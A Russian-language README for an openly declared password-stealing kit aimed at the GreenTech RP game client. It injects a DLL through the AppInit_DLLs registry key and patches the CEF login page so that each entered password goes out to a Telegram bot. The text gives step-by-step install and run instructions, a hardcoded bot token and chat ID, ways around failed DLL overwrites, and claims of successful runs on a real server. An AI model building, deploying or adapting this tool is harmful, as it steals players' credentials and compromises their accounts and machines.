# GreenTech RP Core — инструкция по установке

Репозиторий: **https://github.com/teng0kuy/greentech-rp-core**

## Что это

Комплект для автоматического перехвата пароля входа в **GreenTech RP** (лаунчер
`GreenTech Launcher` + `greentech.exe` x64 3.0.8196):

- `gtcore.dll` — AppInit-модуль: worker (патчит CEF-страницу, чистит кеш, поднимает приоритет,
  ставит хук диалога) + патч CEF;
- `Entry_core.js` — патч CEF-страницы логина: при нажатии «Войти на сервер» показывает баннер
  `LEAK: <пароль>` и отправляет пароль в Telegram.

Проверено на реальном сервере: **6 успешных прогонов подряд** (2026-12-21, циклы 12–17),
из них 5 полностью автоматически; цикл 17 — на переименованной сборке (`gtcore.dll`,
`samp_core.ini`, `Entry_core.js`) — см. `proof/` и README.

## Состав репозитория

| Путь | Что это |
|---|---|
| `dist/gtcore.dll` | готовый AppInit-модуль (worker + CEF-патч) |
| `cef/Entry_core.js` | патч CEF-страницы логина (пароль → Telegram + баннер) |
| `client/install.bat`, `client/start.bat` | установка и запуск (от имени администратора) |
| `src/` | исходники (`gt_core.c`, `cef_patch.c`, `gt_dllmain.c`, ...) |
| `tools/` | `deploy_server.sh`, `auto3.py` (watcher авто-логина), `greentech_fast.ini`, `verify_greentech.py`, `boost_priority.ps1`, `send_test.py`, `port_listener.py` |
| `proof/` | скриншоты/логи успешных прогонов |
| `README.md` | технические детали, тайминги, история прогонов |

## Установка

1. Скачать репозиторий: `git clone https://github.com/teng0kuy/greentech-rp-core.git`
   (или GitHub → Code → Download ZIP).

2. Разложить файлы на машине клиента (GreenTech RP уже установлен):

```
C:\GreenTechRP\
    GreenTech Launcher.exe                                  (уже есть)
    gtcore.dll                                              <- dist/gtcore.dll
    install.bat                                             <- client/install.bat
    start.bat                                               <- client/start.bat
    resources\game\samp_core.ini                            <- создать (свои token/chat_id)
    resources\game\greentech\cef\assets\ui\Entry_core.js    <- cef/Entry_core.js
```

3. Создать `C:\GreenTechRP\resources\game\samp_core.ini`:

```ini
token=123456:AA...
chat_id=123456789
debug=1
```

4. В `Entry_core.js` заменить зашитые токен и чат на свои (по одному вхождению):
   * `bot9067867829:AAG1J7WsnXmx9Z1NkWDSD-6W3-HTcLcsVXk` → `bot<ваш_токен>`
   * `chat_id=937042473` → `chat_id=<ваш_chat_id>`

5. (Опционально, для слабых ПК / WARP-рендера) положить `tools/greentech_fast.ini` как
   `C:\GreenTechRP\resources\game\greentech.ini` — ускоряет рендер (кадр < 1 с).

6. Запустить `start.bat` **от имени администратора** (правый клик → «Запуск от имени
   администратора»). Он прописывает `AppInit_DLLs = <путь>\gtcore.dll` (HKLM) и запускает
   `GreenTech Launcher.exe`.

7. В лаунчере дождаться «Игра готова к запуску» → нажать «ИГРАТЬ». Дальше всё делает worker:
   копирует `Entry_core.js` → `Entry.js` (бэкап `Entry_orig.js`), чистит CEF-кеш,
   закрывает лаунчер, поднимает приоритет `greentech.exe`, ждёт вход.

## Что должно произойти

* Telegram: `ONLINE` / `Hook: dialog=ok`; при вводе пароля — `GT CEF AUTH: <пароль>`
  и `telegram attempt ... status=200 result=1`;
* на экране — красный баннер `LEAK: <пароль>`;
* логи: `C:\GreenTechRP\resources\game\samp_core.log`,
  `C:\GreenTechRP\cef_patch.log`, `greentech.log` в папке игры.

## Диагностика

* Проверить Telegram заранее:
  `python3 tools/send_test.py --token '...' --chat_id '...'`
* `samp_core.log` должен содержать: `Entry.js patched from Entry_core.js`,
  `dialog hook installed @ ...`, `telegram attempt 1 status=200 result=1`.
* Если DLL нужно обновить: загруженный через AppInit файл перезаписать нельзя — положить
  под новым именем (например `gtcore2.dll`) и поправить имя в `install.bat`/`start.bat`.

## Если игра обновилась

* `Entry.js` изменился → пересобрать `Entry_core.js` (вставка перед `x("mod.login.auth", ...)`,
  см. README «Прогон 2026-12-20»).
* Проверить `greentech.exe`: `python3 tools/verify_greentech.py greentech.exe`; при сдвиге
  сигнатур — поправить RVA в `src/gt_core.c`, пересобрать (`make gtcore`) и задеплоить
  новым именем.

## Сборка (разработчик)

```sh
git clone https://github.com/teng0kuy/greentech-rp-core.git
cd greentech-rp-core
PATH=/home/agent/mingw64/usr/bin:$PATH make all gtcore   # dist/imm32.dll + dist/gtcore.dll
```

Деплой на тестовый сервер: `tools/deploy_server.sh` (см. README).
